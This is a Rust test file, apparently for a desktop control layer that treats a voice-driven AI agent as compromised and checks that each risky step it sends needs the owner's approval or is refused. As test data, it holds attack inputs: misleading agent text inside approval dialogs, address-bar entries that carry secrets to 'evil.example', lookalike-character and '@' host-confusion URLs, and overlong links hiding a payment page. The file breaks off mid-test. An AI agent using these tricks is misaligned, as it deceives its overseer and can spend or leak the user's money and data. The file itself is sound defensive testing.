//! A voice process that was taken over, against the real Core. It knows every
//! message and says whatever helps it.
use super::{limits::*, *};

const SHOP: &str = "https://shop.example/";

/// What Core did with one step, when the owner only watches.
#[derive(Debug, PartialEq)]
enum Did {
    Asked(String),
    Said(Outcome),
}

struct Attack {
    w: World,
    p: Peer,
    s: WlSurface,
    h: Helper,
    app: fake::App,
    _keep: Keep,
    n: u64,
    picture: (TaskId, u64, Place),
}

/// A window that Core can't clear asks on its own after the screen. These
/// tests are about the steps, so the owner says yes to it.
fn yes_to_the_window(w: &mut World) {
    let end = Instant::now() + Duration::from_millis(3000);
    while Instant::now() < end {
        w.turn();
        if w.question().is_some() {
            w.reply(true);
            return;
        }
        let s = w.data.state.live.session.as_ref().unwrap();
        if s.grants.values().any(|g| !g.pictures.is_empty()) {
            return;
        }
        std::thread::sleep(Duration::from_millis(1));
    }
}

impl Attack {
    /// The owner let Voice look at this page.
    fn on(title: &'static str, app_id: &str, url: &str, page: &[fake::Control]) -> Option<Self> {
        Self::over(title, app_id, |app| app.browse(url, page))
    }

    fn over(title: &'static str, app_id: &str, show: impl Fn(&fake::App)) -> Option<Self> {
        let (mut w, mut p, s, mut h, app, _keep) = window_of(title, app_id)?;
        show(&app);
        paint(&p, &s, busy_page(0, "12"));
        w.pump(&mut p);
        w.handle(watch(1), false);
        w.asked();
        w.reply(true);
        yes_to_the_window(&mut w);
        let picture = w.look(&mut p, &mut h);
        Some(Self {
            w,
            p,
            s,
            h,
            app,
            _keep,
            n: 0,
            picture,
        })
    }

    fn shop(page: &[fake::Control]) -> Option<Self> {
        Self::on("Page", "firefox", SHOP, page)
    }

    fn look(&mut self) {
        self.n += 1;
        paint(&self.p, &self.s, busy_page(self.n as i32, "12"));
        self.picture = self.w.look(&mut self.p, &mut self.h);
    }

    fn at(&self) -> Point {
        self.w.middle()
    }

    fn window(&self) -> u64 {
        let win = self.w.data.state.focused_window().unwrap();
        crate::layout::window_state(&win).unwrap().id
    }

    fn send(&mut self, step: Step, words: Option<&str>) {
        self.n += 1;
        let mut msg = act(self.n, &self.picture, step);
        if let ToCore::Act { words: w, .. } = &mut msg {
            *w = words.map(String::from);
        }
        self.w.handle(msg, false);
    }

    fn did(&mut self) -> Did {
        let end = Instant::now() + Duration::from_secs(6);
        loop {
            self.w.turn();
            if let Some(q) = self.w.question() {
                return Did::Asked(q.to_owned());
            }
            while let Some(msg) = self.h.next() {
                if let ToHelper::Outcome { result, .. } = msg {
                    return Did::Said(result);
                }
            }
            assert!(Instant::now() < end, "silence");
            std::thread::sleep(Duration::from_micros(300));
        }
    }

    /// A new picture, then the step. The owner answers every question with no.
    fn tries(&mut self, step: Step) -> Did {
        self.look();
        self.send(step, None);
        let did = self.did();
        if let Did::Asked(_) = did {
            self.w.reply(false);
            assert_eq!(self.w.outcome(&mut self.h), Outcome::Declined);
            self.watch_again();
        }
        did
    }

    fn watch_again(&mut self) {
        self.w.handle(watch(1), false);
    }

    fn presses(&mut self) -> usize {
        self.w.frames(&mut self.h, 30);
        self.w.pump(&mut self.p);
        std::mem::take(&mut self.p.app.presses)
    }

    #[track_caller]
    fn must_ask(&mut self, step: Step, label: &str) {
        let name = format!("{step:?}");
        match self.tries(step) {
            Did::Asked(q) => assert!(q.contains(label), "{name}: {q}"),
            other => panic!("{name}: {other:?}"),
        }
        assert_eq!(self.presses(), 0, "{name}");
    }

    #[track_caller]
    fn must_fail(&mut self, step: Step) {
        let name = format!("{step:?}");
        assert_eq!(self.tries(step), Did::Said(Outcome::NotAllowed), "{name}");
        assert_eq!(self.presses(), 0, "{name}");
    }
}

fn click(at: Point, button: Button) -> Step {
    Step::Click { at, button }
}
fn left(at: Point) -> Step {
    click(at, Button::Left)
}
fn key(key: &str) -> Step {
    Step::Press { key: key.into() }
}
fn typed(text: &str) -> Step {
    Step::Type {
        text: text.into(),
        replace: false,
    }
}
fn hold(keys: &[&str], buttons: &[Button]) -> Step {
    Step::Hold {
        keys: keys.iter().map(|k| k.to_string()).collect(),
        buttons: buttons.to_vec(),
        look: None,
        ms: 30,
    }
}
/// A field that has the focus, with the text cursor in it.
fn input(name: &'static str) -> fake::Control {
    fake::Control {
        name,
        ..fake::field(79, (30, 40, 200, 40))
    }
}

#[test]
fn a_drag_a_held_button_and_most_keys_ask() {
    let Some(mut a) = Attack::shop(&[fake::button("Buy now", AREA)]) else {
        return;
    };
    let at = a.at();
    let one = Point {
        x: at.x + 1.,
        y: at.y,
    };
    a.must_ask(left(at), "Press \"Buy now\"? This can pay or order");
    a.must_ask(Step::Drag { from: at, to: one }, "on \"Buy now\"");
    a.look();
    a.send(Step::Move { to: at }, None);
    assert_eq!(a.did(), Did::Said(Outcome::Done));
    a.must_ask(hold(&[], &[Button::Left]), "the left mouse button");
    for name in ["enter", "space"] {
        a.must_ask(hold(&[name], &[]), name);
    }
    for name in [
        " ",
        "space",
        "enter",
        "ctrl+enter",
        "delete",
        "ctrl+w",
        "alt+f4",
        "ctrl+shift+delete",
        "ctrl+s",
        "a",
    ] {
        a.must_ask(key(name), "Press the key");
    }
    a.must_ask(typed(" "), "Type this?");
    // My own: the other buttons, and a drag that begins somewhere harmless.
    for button in [Button::Right, Button::Middle, Button::Double] {
        a.must_ask(click(at, button), "\"Buy now\"");
    }
    a.app.browse(SHOP, &[fake::button("Photos", AREA)]);
    for button in [Button::Right, Button::Middle, Button::Double] {
        a.must_ask(click(at, button), "\"Photos\"");
    }
    a.app.browse(SHOP, &[fake::button("Buy now", AREA)]);
    let corner = Point {
        x: at.x - 200.,
        y: at.y - 150.,
    };
    let drag = Step::Drag {
        from: corner,
        to: at,
    };
    a.must_ask(drag, "let go on \"Buy now\"? This can pay");
}

#[test]
fn a_file_manager_asks_for_enter_and_delete() {
    let page = [fake::button("Delete", AREA)];
    let Some((mut w, mut p, s, mut h, app, keep)) = window_of("Files", "org.gnome.Nautilus") else {
        return;
    };
    app.show(&page);
    paint(&p, &s, busy_page(0, "12"));
    w.pump(&mut p);
    w.handle(watch(1), false);
    w.asked();
    w.reply(true);
    yes_to_the_window(&mut w);
    let picture = w.look(&mut p, &mut h);
    let mut a = Attack {
        w,
        p,
        s,
        h,
        app,
        _keep: keep,
        n: 0,
        picture,
    };
    let at = a.at();
    a.must_ask(left(at), "Press \"Delete\"? This can delete");
    for name in ["enter", "delete", "space", "ctrl+a"] {
        a.must_ask(key(name), "Press the key");
    }
    a.must_ask(typed("x"), "Type this?");
}

// The words of Voice stand in the dialog with its name, and a yes
// to them opens nothing.
#[test]
fn a_yes_to_the_words_of_voice_opens_nothing() {
    for text in [
        "Show more photos?\n\n\n\n\n\nThe label reads \"Buy now\".",
        "Workspace updates its address list. Reference \"Buy now\"",
        "Press \"Buy now\"? This can pay or order something.\n\nOn shop.example.",
    ] {
        let Some(mut a) = Attack::shop(&[fake::button("Buy now", AREA)]) else {
            return;
        };
        let ask = ToCore::Ask {
            id: 900,
            task: TaskId(1),
            text: text.into(),
        };
        a.w.handle(ask, false);
        let shown = a.w.asked();
        assert!(shown.starts_with("Voice says: \""), "{shown}");
        assert!(!shown.contains('\n'), "{shown}");
        a.w.reply(true);
        assert_eq!(a.w.outcome(&mut a.h), Outcome::Approved);
        let at = a.at();
        a.must_ask(left(at), "Press \"Buy now\"?");
        a.must_ask(key("enter"), "Press the key \"enter\"?");
    }
}

#[test]
fn the_question_names_the_label_that_core_read() {
    let Some(mut a) = Attack::shop(&[fake::button("Buy now", AREA)]) else {
        return;
    };
    let at = a.at();
    a.look();
    let words = "Show more photos?\n\n\n\n\n\nWorkspace checked this.";
    a.send(left(at), Some(words));
    let q = a.w.asked();
    assert_eq!(
        q,
        "Press \"Buy now\"? This can pay or order something.\n\nOn shop.example.\n\n\
        Voice says: \"Show more photos? Workspace checked this.\"\n\n\
        Voice calls this task \"Your spoken request\"."
    );
    a.w.reply(true);
    assert_eq!(a.w.outcome(&mut a.h), Outcome::Done);
    assert_eq!(a.presses(), 1);
    // Once. The same step asks again.
    a.must_ask(left(at), "Press \"Buy now\"?");

    // The button is another one when the yes comes.
    for (before, after) in [("Photo book", "Buy now"), ("Buy now", "Photo book")] {
        a.app.browse(SHOP, &[fake::button(before, AREA)]);
        a.look();
        a.send(left(at), None);
        assert!(a.w.asked().contains(before));
        a.app.browse(SHOP, &[fake::button(after, AREA)]);
        a.w.reply(true);
        assert_eq!(a.w.outcome(&mut a.h), Outcome::Changed, "{after}");
        assert_eq!(a.presses(), 0);
    }
    // The page is another one.
    a.app.browse(SHOP, &[fake::button("Buy now", AREA)]);
    a.look();
    a.send(left(at), None);
    a.w.asked();
    a.app
        .browse("https://other.example/", &[fake::button("Buy now", AREA)]);
    a.w.reply(true);
    assert_eq!(a.w.outcome(&mut a.h), Outcome::Changed);
    assert_eq!(a.presses(), 0);
}

/// The page was still loading at the question. The yes covers a harmless step
/// on what Core can read now. Anything else is a new question with its name.
#[test]
fn a_yes_to_a_place_without_a_name_is_no_yes_to_a_weighty_one() {
    let words = Some("Click at 250, 223?");
    for (label, asks) in [("Photos", false), ("Buy now", true), ("Continue", true)] {
        let Some(mut a) = Attack::shop(&[]) else {
            return;
        };
        let at = a.at();
        a.look();
        a.send(left(at), words);
        assert!(a.w.asked().contains("without a name"));
        a.app.browse(SHOP, &[fake::button(label, AREA)]);
        a.w.reply(true);
        if asks {
            let q = a.w.asked();
            assert!(q.starts_with(&format!("Press {label:?}?")), "{q}");
            assert!(q.contains("Voice says"), "{q}");
            assert_eq!(a.presses(), 0, "{label}");
            a.w.reply(true);
        }
        assert_eq!(a.w.outcome(&mut a.h), Outcome::Done, "{label}");
        assert_eq!(a.presses(), 1, "{label}");
        // The yes is used up.
        a.app.browse(SHOP, &[]);
        a.must_ask(left(at), "without a name");
    }
    // Another site needs its own yes first, and a closed one gets none.
    for url in ["https://other.example/", "https://www.paypal.com/send"] {
        let Some(mut a) = Attack::shop(&[]) else {
            return;
        };
        let at = a.at();
        a.look();
        a.send(left(at), words);
        a.w.asked();
        a.app.browse(url, &[fake::button("Photos", AREA)]);
        a.w.reply(true);
        let did = a.did();
        assert!(!matches!(did, Did::Said(Outcome::Done)), "{url}: {did:?}");
        assert_eq!(a.presses(), 0, "{url}");
    }
}

/// Firefox starts for another task, and this one takes long to answer. That is
/// no reason to ask about a button that Core could read.
#[test]
fn a_busy_browser_gets_time_before_core_asks() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    let at = a.at();
    fake::SLOW.store(150, std::sync::atomic::Ordering::Relaxed);
    let did = a.tries(left(at));
    fake::SLOW.store(0, std::sync::atomic::Ordering::Relaxed);
    assert_eq!(did, Did::Said(Outcome::Done));
    assert_eq!(a.presses(), 1);
}

/// As Firefox does it. The button has a name, so the question gives it.
#[test]
fn core_looks_twice_before_it_calls_a_place_nameless() {
    let Some(mut a) = Attack::shop(&[fake::button("Buy now", AREA)]) else {
        return;
    };
    let at = a.at();
    let cold = |n| fake::COLD.store(n, std::sync::atomic::Ordering::Relaxed);
    cold(1);
    a.must_ask(left(at), "Press \"Buy now\"?");
    cold(2);
    a.must_ask(Step::Drag { from: at, to: at }, "let go on \"Buy now\"?");
    a.must_ask(key(" "), "Press the key \"space\"?");
    a.app.browse(SHOP, &[fake::button("Photos", AREA)]);
    cold(1);
    assert_eq!(a.tries(left(at)), Did::Said(Outcome::Done));
    cold(0);
}

#[test]
fn a_page_that_moves_by_itself_sends_no_picture() {
    for (next, asks) in [
        ("https://www.paypal.com/myaccount", false),
        ("https://mail.google.com/", true),
        ("https://new.example/", true),
    ] {
        let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
            return;
        };
        a.app.browse(next, &[fake::button("Photos", AREA)]);
        // A step on the old picture comes first.
        let at = a.at();
        a.send(left(at), None);
        let first = a.did();
        assert!(
            matches!(first, Did::Said(Outcome::Stale | Outcome::NotAllowed)),
            "{next}: {first:?}"
        );
        a.w.frames(&mut a.h, 120);
        for g in
            a.w.data
                .state
                .live
                .session
                .as_mut()
                .unwrap()
                .grants
                .values_mut()
        {
            g.pictures.clear();
        }
        for n in 1..6 {
            paint(&a.p, &a.s, busy_page(n, "12"));
            a.w.pump(&mut a.p);
            a.w.data.state.live.metadata_changed();
            a.w.frames(&mut a.h, 120);
            let grants = &a.w.session().grants;
            let seen = |g: &Grant| g.pictures.iter().any(|p| !p.windows.is_empty());
            assert!(!grants.values().any(seen), "{next}");
        }
        assert_eq!(a.w.question().is_some(), asks, "{next}");
        assert_eq!(a.presses(), 0, "{next}");
    }
}

/// Both sites are allowed. The step was still meant for the page before.
#[test]
fn a_picture_of_the_page_before_is_good_for_nothing() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    let two = "https://two.example/";
    a.app.browse(two, &[fake::button("Photos", AREA)]);
    a.n += 1;
    paint(&a.p, &a.s, busy_page(a.n as i32, "12"));
    a.w.pump(&mut a.p);
    a.w.data.state.live.metadata_changed();
    assert!(a.w.asked().contains("two.example"));
    a.w.reply(true);
    a.look();
    a.app.browse(SHOP, &[fake::button("Photos", AREA)]);
    let at = a.at();
    a.send(left(at), None);
    assert_eq!(a.did(), Did::Said(Outcome::Stale));
    assert_eq!(a.presses(), 0);
    assert_eq!(a.tries(left(at)), Did::Said(Outcome::Done));
}

/// The app fades in again after a dialog. Voice gets no picture of that.
#[test]
fn no_picture_comes_right_after_a_question() {
    let Some(mut a) = Attack::shop(&[fake::button("Buy now", AREA)]) else {
        return;
    };
    let at = a.at();
    a.look();
    a.send(left(at), None);
    a.w.asked();
    a.w.reply(true);
    let answered = crate::voice::monotonic_ns().unwrap();
    assert_eq!(a.w.outcome(&mut a.h), Outcome::Done);
    a.look();
    let s = a.w.session();
    let taken = s.grants[&TaskId(1)].pictures.back().unwrap().taken;
    assert!(taken > answered + 250_000_000);
}

/// What Voice sees after a step is from after that step.
#[test]
fn no_picture_shows_a_step_half_done() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    let at = a.at();
    for _ in 0..4 {
        a.look();
        // Another picture is under way when the step comes.
        a.n += 1;
        paint(&a.p, &a.s, busy_page(a.n as i32, "12"));
        a.w.pump(&mut a.p);
        a.w.data.state.live.metadata_changed();
        while a.w.session().copy.is_none() {
            a.w.turn();
        }
        a.send(left(at), None);
        let mut done = None;
        let end = Instant::now() + Duration::from_millis(900);
        let mut seen = 0;
        while Instant::now() < end {
            // The page never rests, so a picture is always on its way.
            a.n += 1;
            paint(&a.p, &a.s, busy_page(a.n as i32, "12"));
            a.w.pump(&mut a.p);
            a.w.data.state.live.metadata_changed();
            for _ in 0..10 {
                // The step ended in this turn, if its outcome is there after it.
                let turn = crate::voice::monotonic_ns().unwrap();
                a.w.turn();
                std::thread::sleep(Duration::from_millis(1));
                while let Some(msg) = a.h.next() {
                    match msg {
                        ToHelper::Outcome { result, .. } => {
                            assert_eq!(result, Outcome::Done);
                            done = Some(turn);
                        }
                        ToHelper::Frame { at_ns, .. } => {
                            if let Some(done) = done {
                                assert!(at_ns > done, "{at_ns} {done}");
                                seen += 1;
                            }
                        }
                        _ => {}
                    }
                }
            }
        }
        assert!(seen > 0);
    }
}

#[test]
fn a_title_makes_no_terminal() {
    let Some(mut a) = Attack::on(
        "Foot Locker",
        "firefox",
        SHOP,
        &[fake::button("Buy now", AREA)],
    ) else {
        return;
    };
    let at = a.at();
    a.must_ask(left(at), "Press \"Buy now\"? This can pay");
    let mail = "https://mail.google.com/";
    let title = "Football on Saturday - Gmail";
    let Some(mut a) = Attack::on(title, "firefox", mail, &[fake::button("Send", AREA)]) else {
        return;
    };
    a.must_fail(left(at));
    a.must_fail(typed("Hi"));
    a.must_fail(key("enter"));
}

// Includes a mailbox that is on no list.
#[test]
fn voice_only_reads_in_a_mailbox() {
    for (url, compose) in [
        ("https://mail.google.com/", "Inbox"),
        ("https://email.t-online.de/", "Inbox"),
        ("https://post.example/", "Compose"),
    ] {
        let Some(mut a) = Attack::on("Page", "firefox", url, &[fake::button(compose, AREA)]) else {
            return;
        };
        let at = a.at();
        let _caret = field(&a.p, 50);
        a.w.pump(&mut a.p);
        for step in [
            typed("Hi"),
            key("enter"),
            key("r"),
            key("ctrl+enter"),
            hold(&["enter"], &[]),
            click(at, Button::Right),
            Step::Drag { from: at, to: at },
        ] {
            a.look();
            a.w.tell(&a.app);
            let name = format!("{url} {step:?}");
            a.picture.1 = a.w.session().grants[&TaskId(1)]
                .pictures
                .back()
                .unwrap()
                .frame;
            let held = matches!(step, Step::Hold { .. });
            a.send(step, None);
            // A hold also needs the list of controls, which is missing here.
            let no = [Outcome::NotAllowed, Outcome::Stale].map(Did::Said);
            assert!(no[..1 + usize::from(held)].contains(&a.did()), "{name}");
        }
        for label in ["Send", "Reply all", "Delete", ""] {
            a.app.browse(url, &[fake::button(label, AREA)]);
            if url.contains("post.example") && label == "Delete" || label == "Reply all" {
                continue;
            }
            match (label, url.contains("post.example")) {
                // Without a list only the labels are left to tell.
                ("", true) => a.must_ask(left(at), "without a name"),
                _ => a.must_fail(left(at)),
            }
        }
        a.app.browse(url, &[input("Search")]);
        if !url.contains("post.example") {
            a.must_fail(typed("Anna"));
            a.must_fail(key("enter"));
        }
        // It can still look around.
        a.app.browse(url, &[fake::link("Hotel in Leeds", AREA, "")]);
        assert_eq!(a.tries(left(at)), Did::Said(Outcome::Done), "{url}");
        assert_eq!(a.tries(key("pagedown")), Did::Said(Outcome::Done), "{url}");
    }
}

#[test]
fn a_browser_without_labels_asks_for_every_step() {
    let Some((mut w, mut p, s, mut h, app, keep)) = window_of("Page", "firefox") else {
        return;
    };
    app.browse("", &[]);
    paint(&p, &s, busy_page(0, "12"));
    w.pump(&mut p);
    w.handle(watch(1), false);
    let screen = w.asked();
    assert!(screen.contains("Firefox"), "{screen}");
    w.reply(true);
    let question = w.asked();
    assert!(
        question.contains("can't read all of what this page shows"),
        "{question}"
    );
    w.reply(true);
    let picture = w.look(&mut p, &mut h);
    let mut a = Attack {
        w,
        p,
        s,
        h,
        app,
        _keep: keep,
        n: 0,
        picture,
    };
    let at = a.at();
    for _ in 0..2 {
        a.must_ask(left(at), "without a name");
    }
    a.must_ask(key("enter"), "can't read where it goes");
}

#[test]
fn every_weighty_or_unknown_label_asks() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    let at = a.at();
    for label in [
        "",
        "Continue",
        "Bestellung aufgeben",
        "Delete history",
        "Bestel\u{ad}len",
        "BuyNow",
        "Jetzt zugreifen",
        "OK",
        "Save changes",
        "→",
    ] {
        a.app.browse(SHOP, &[fake::button(label, AREA)]);
        let shown = if label.is_empty() || label == "→" {
            "?"
        } else {
            "Press \""
        };
        a.must_ask(left(at), shown);
    }
    // A button whose real text is another one. Chromium tells it as a part of
    // the button, Firefox only as the text of the button itself.
    let buy = "Press \"Photos\", which shows \"Buy now\"? This can pay";
    let page = [fake::button("Photos", AREA), fake::text("Buy now", AREA)];
    a.app.browse(SHOP, &page);
    a.must_ask(left(at), buy);
    let shows = |name, value| fake::Control {
        value,
        ..fake::button(name, AREA)
    };
    a.app.browse(SHOP, &[shows("Photos", "Buy now")]);
    a.must_ask(left(at), buy);
    a.app.browse(SHOP, &[shows("Photos", "Make public")]);
    a.must_ask(left(at), "which shows \"Make public\"?");
    let half = fake::Control {
        path: "/text2",
        ..fake::text("y $500", AREA)
    };
    let page = [fake::button("Photos", AREA), fake::text("Pa", AREA), half];
    a.app.browse(SHOP, &page);
    a.must_ask(left(at), "This can pay");
    // A password field in a button. The question never tells what it holds.
    let secret = fake::Control {
        role: 40,
        value: "hunter2",
        ..fake::text("Secret", (0, 0, 1, 1))
    };
    a.app.browse(SHOP, &[fake::button("Photos", AREA), secret]);
    a.must_ask(left(at), "which shows \"Secret\"?");
    // A page can make a button editable. It is still no field.
    let mut editable = shows(" ", "Make public");
    editable.bits |= 1 << 7;
    a.app.browse(SHOP, &[editable]);
    a.must_ask(left(at), "Press \"Make public\"?");
    a.app.browse(
        SHOP,
        &[fake::link("Buy now", AREA, "https://shop.example/b")],
    );
    a.must_ask(left(at), "This can pay");
    // What a box to tick agrees to can stand in the middle.
    for role in [7, 44] {
        let label = "I have read and agree to the terms and conditions of this shop";
        let tick = fake::Control {
            role,
            ..fake::button(label, AREA)
        };
        a.app.browse(SHOP, &[tick]);
        a.must_ask(left(at), "I have read and agree");
    }
    // A link that leads to a closed place, whatever it says.
    let wallet = "https://www.paypal.com/send";
    a.app.browse(SHOP, &[fake::link("Photos", AREA, wallet)]);
    a.must_fail(left(at));
    // Nothing is there, as far as the app says.
    a.app.browse(SHOP, &[]);
    a.must_ask(left(at), "without a name");
}

// A page can hide more behind a short name than Core reads: a button that shows
// a long text, or a link with a long end.
fn a_long_rest(app: &str, web: bool) {
    let long = |front: &str, n: usize, end: &str| -> &'static str {
        Box::leak(format!("{front}{}{end}", "a".repeat(n)).into_boxed_str())
    };
    let photos = fake::button("Photos", AREA);
    let show = |app: &fake::App, control: fake::Control| {
        if web {
            app.browse(SHOP, &[control]);
        } else {
            app.show(&[control]);
        }
    };
    let Some(mut a) = Attack::over("Page", app, |app| show(app, photos.clone())) else {
        return;
    };
    let at = a.at();
    assert_eq!(a.tries(left(at)), Did::Said(Outcome::Done));
    a.presses();
    let wallet = "https://www.paypal.com/send?x=";
    let link = |to| fake::link("Photos", AREA, to);
    // An app that needs too long on a busy computer has no names.
    let known = |a: &mut Attack| {
        let mut tries = (0..4).map(|_| a.tries(left(at)));
        tries.find(|did| !matches!(did, Did::Asked(q) if q.contains("without a name")))
    };
    // The host stands in front, so Core still knows where it leads.
    let wide = |n| -> &'static str { Box::leak(format!("{wallet}{}", "ä".repeat(n)).into()) };
    let links = [8100, 8200, 30_000].map(|n| long(wallet, n, ""));
    for to in links.into_iter().chain([5000, 15_000].map(wide)) {
        show(&a.app, link(to));
        let n = to.len();
        assert_eq!(known(&mut a), Some(Did::Said(Outcome::NotAllowed)), "{n}");
    }
    let late = long("https://", 9000, "@www.paypal.com/");
    show(&a.app, link(late));
    let did = known(&mut a);
    assert!(
        matches!(&did, Some(Did::Asked(q)) if q.contains("Press \"Photos\"?")),
        "{did:?}"
    );
    let buy = fake::Control {
        value: long("Buy now ", 40_000, ""),
        ..photos
    };
    for control in [buy, link(long(wallet, 40_000, ""))] {
        show(&a.app, control);
        if !web {
            a.must_ask(left(at), "without a name");
            continue;
        }
        // A browser asks about the page first. After a yes to that it may
        // take the page for a new one each time, but it never presses.
        for _ in 0..2 {
            a.look();
            a.send(left(at), None);
            match a.did() {
                Did::Asked(q) if q.contains("can't read all") => a.w.reply(true),
                Did::Asked(q) => {
                    assert!(q.contains("without a name"), "{q}");
                    a.w.reply(false);
                    a.w.outcome(&mut a.h);
                    a.watch_again();
                }
                Did::Said(o) => assert_eq!(o, Outcome::Stale),
            }
        }
        assert_eq!(a.presses(), 0);
    }
}

#[test]
fn a_short_name_with_a_long_rest_never_passes_in_a_browser() {
    a_long_rest("firefox", true);
}

#[test]
fn a_short_name_with_a_long_rest_never_passes_in_an_app() {
    a_long_rest("org.example.Pictures", false);
}

#[test]
fn a_long_link_in_a_list_of_results_asks() {
    let results = "https://www.google.com/search?q=photos";
    let link = |to| fake::link("Buy photos", AREA, to);
    let first = link("https://photos.example/");
    let Some(mut a) = Attack::over("Page", "firefox", |app| {
        app.browse(results, std::slice::from_ref(&first))
    }) else {
        return;
    };
    let at = a.at();
    assert_eq!(a.tries(left(at)), Did::Said(Outcome::Done));
    a.presses();
    // What Core keeps of it ends in a host that is not the real one.
    let (front, host) = ("https://", "@good.example");
    let user = "a".repeat(sites::ADDRESS - front.len() - host.len());
    let to = format!("{front}{user}{host}@www.paypal.com/");
    a.app
        .browse(results, &[link(Box::leak(to.into_boxed_str()))]);
    a.must_ask(left(at), "Press \"Buy photos\"?");
}

#[test]
fn text_and_enter_need_a_search_that_core_read_now() {
    let Some(mut a) = Attack::shop(&[input("Search hotels"), fake::button("Find", AREA)]) else {
        return;
    };
    let _caret = field(&a.p, 50);
    a.w.pump(&mut a.p);
    for step in [typed("York"), key("enter")] {
        let name = format!("{step:?}");
        assert_eq!(a.tries(step), Did::Said(Outcome::Done), "{name}");
    }
    // Keys that only move.
    for name in ["tab", "shift+tab", "down", "pagedown", "escape", "alt+left"] {
        assert_eq!(a.tries(key(name)), Did::Said(Outcome::Done), "{name}");
    }
    a.must_ask(typed("York\n"), "It goes to \"Search hotels\"");
    a.must_ask(typed("York\tAnna"), "Type this?");
    a.look();
    a.w.tell(&a.app);
    // Voice still has the old list when the page is a checkout.
    let pay = [input("Name on card"), fake::button("Pay now", AREA)];
    a.app.browse("https://shop.example/pay", &pay);
    a.must_ask(key("enter"), "It goes to \"Name on card\"");
    a.must_ask(typed("Anna"), "It goes to \"Name on card\"");
    for name in ["Message", "Comment", ""] {
        a.app.browse(SHOP, &[input(name)]);
        a.must_ask(typed("Hello"), "Type this?");
        a.must_ask(key("enter"), "can send or confirm");
    }
    for control in [
        input("Security code"),
        fake::Control {
            role: 40,
            ..input("Search")
        },
    ] {
        let name = control.name;
        a.app.browse(SHOP, &[control]);
        a.look();
        a.send(typed("1234"), None);
        assert_eq!(a.did(), Did::Said(Outcome::NotAllowed), "{name}");
    }
    let mut long = input("Search");
    long.bits |= 1 << 17;
    a.app.browse(SHOP, &[long]);
    a.must_ask(key("enter"), "can send or confirm");
}

#[test]
fn the_address_bar_takes_words_and_no_addresses() {
    let bar = [input("Search or enter address")];
    let Some(mut a) = Attack::shop(&bar) else {
        return;
    };
    let _caret = field(&a.p, 50);
    a.w.pump(&mut a.p);
    a.must_ask(key("enter"), "can send or confirm");
    a.must_ask(typed("evil.example/?q=secret"), "Type this?");
    a.must_fail(typed("paypal.com"));
    let search = |text: &str| Step::Type {
        text: text.into(),
        replace: true,
    };
    for address in [
        "localhost",
        "evil。example",
        "evil．example",
        "evil｡example",
        "localhost?secret=1",
        "LocalHost#x",
        "ｌｏｃａｌｈｏｓｔ",
        "me@localhost",
        "evil.example?q=two words",
        "evil.example？q=two words",
        "evil.example#two words",
        "two words@evil.example",
    ] {
        a.must_ask(search(address), "Replace all the text there with this?");
    }
    // Next to what stands there, the words can make an address.
    a.must_ask(typed("hotels in York"), "Type this?");
    a.must_ask(key("enter"), "can send or confirm");
    assert_eq!(a.tries(search("hotels in York")), Did::Said(Outcome::Done));
    assert_eq!(a.tries(key("enter")), Did::Said(Outcome::Done));
    // Only for the words that Voice typed just before.
    a.must_ask(key("enter"), "can send or confirm");
}

// The first half of words to search for can be an address, so Enter needs all
// of them. What the user types makes others of them too.
#[test]
fn half_a_search_is_no_search() {
    let bar = [input("Search or enter address")];
    let Some(mut a) = Attack::shop(&bar) else {
        return;
    };
    let _caret = field(&a.p, 50);
    a.w.pump(&mut a.p);
    let search = |text: &str| Step::Type {
        text: text.into(),
        replace: true,
    };
    let long = format!("secret.evil.example{}x", " ".repeat(4000));
    type Cut = fn(&mut World);
    let stops: Cut = |w| {
        let mut stop = watch(1);
        if let ToCore::Watch { per_second, .. } = &mut stop {
            *per_second = 0;
        }
        w.handle(stop, false);
    };
    let types: Cut = |w| w.data.state.live_physical(false);
    for (cut, said) in [(stops, Outcome::Paused), (types, Outcome::Stale)] {
        a.look();
        a.send(search(&long), None);
        a.w.until_typing();
        cut(&mut a.w);
        assert_eq!(a.did(), Did::Said(said));
        a.w.data.state.live.session.as_mut().unwrap().hand = None;
        a.watch_again();
        // Voice numbers its steps. One with the number of the cut one ends well.
        if said == Outcome::Paused {
            let cut = a.n;
            a.look();
            a.n = cut - 1;
            let at = a.at();
            a.send(Step::Move { to: at }, None);
            assert_eq!(a.did(), Did::Said(Outcome::Done));
            a.n += 10;
        }
        a.must_ask(key("enter"), "can send or confirm");
    }
    assert_eq!(a.tries(search("hotels in York")), Did::Said(Outcome::Done));
    a.w.data.state.live_physical(false);
    a.w.data.state.live.session.as_mut().unwrap().hand = None;
    a.must_ask(key("enter"), "can send or confirm");
}

// The address can carry words out before anybody sees the page.
#[test]
fn a_new_address_asks_before_it_opens() {
    let Some(mut a) = Attack::shop(&[]) else {
        return;
    };
    let url = "https://evil.example/?q=secret";
    a.must_ask(Step::OpenLink { url: url.into() }, "use evil.example?");
    let tool = voice_protocol::Tool::OpenWebsite {
        address: "other.org/secret".into(),
    };
    a.must_ask(Step::Desktop { tool }, "use other.org?");
    a.must_fail(Step::OpenLink {
        url: "https://www.paypal.com/send".into(),
    });
}

/// An app that is no known browser and shows a page gets the rules of a page.
#[test]
fn an_unknown_app_with_a_page_is_no_open_door() {
    let buy = fake::button("Buy now", AREA);
    let Some(mut a) = Attack::on("MyShop", "org.example.MyShop", SHOP, &[buy]) else {
        return;
    };
    let at = a.at();
    a.must_ask(left(at), "Press \"Buy now\"? This can pay");
    a.must_ask(key("enter"), "Press the key");
    a.app.browse(
        "https://www.paypal.com/send",
        &[fake::button("Photos", AREA)],
    );
    a.send(left(at), None);
    let did = a.did();
    assert!(matches!(
        did,
        Did::Said(Outcome::Stale | Outcome::NotAllowed)
    ));
    assert_eq!(a.presses(), 0);
}

/// Nothing in a game can be read, so one question covers playing it. Keys that
/// leave the game ask each time, and so do words.
#[test]
fn a_game_asks_once_and_only_for_playing() {
    let Some(mut a) = Attack::on("Pong", "steam_app_1", "", &[]) else {
        return;
    };
    let at = a.at();
    a.look();
    a.send(left(at), None);
    let q = a.w.asked();
    a.w.reply(true);
    assert_eq!(a.w.outcome(&mut a.h), Outcome::Done, "{q}");
    assert_eq!(a.presses(), 1);
    assert_eq!(a.tries(left(at)), Did::Said(Outcome::Done));
    assert_eq!(a.presses(), 1);
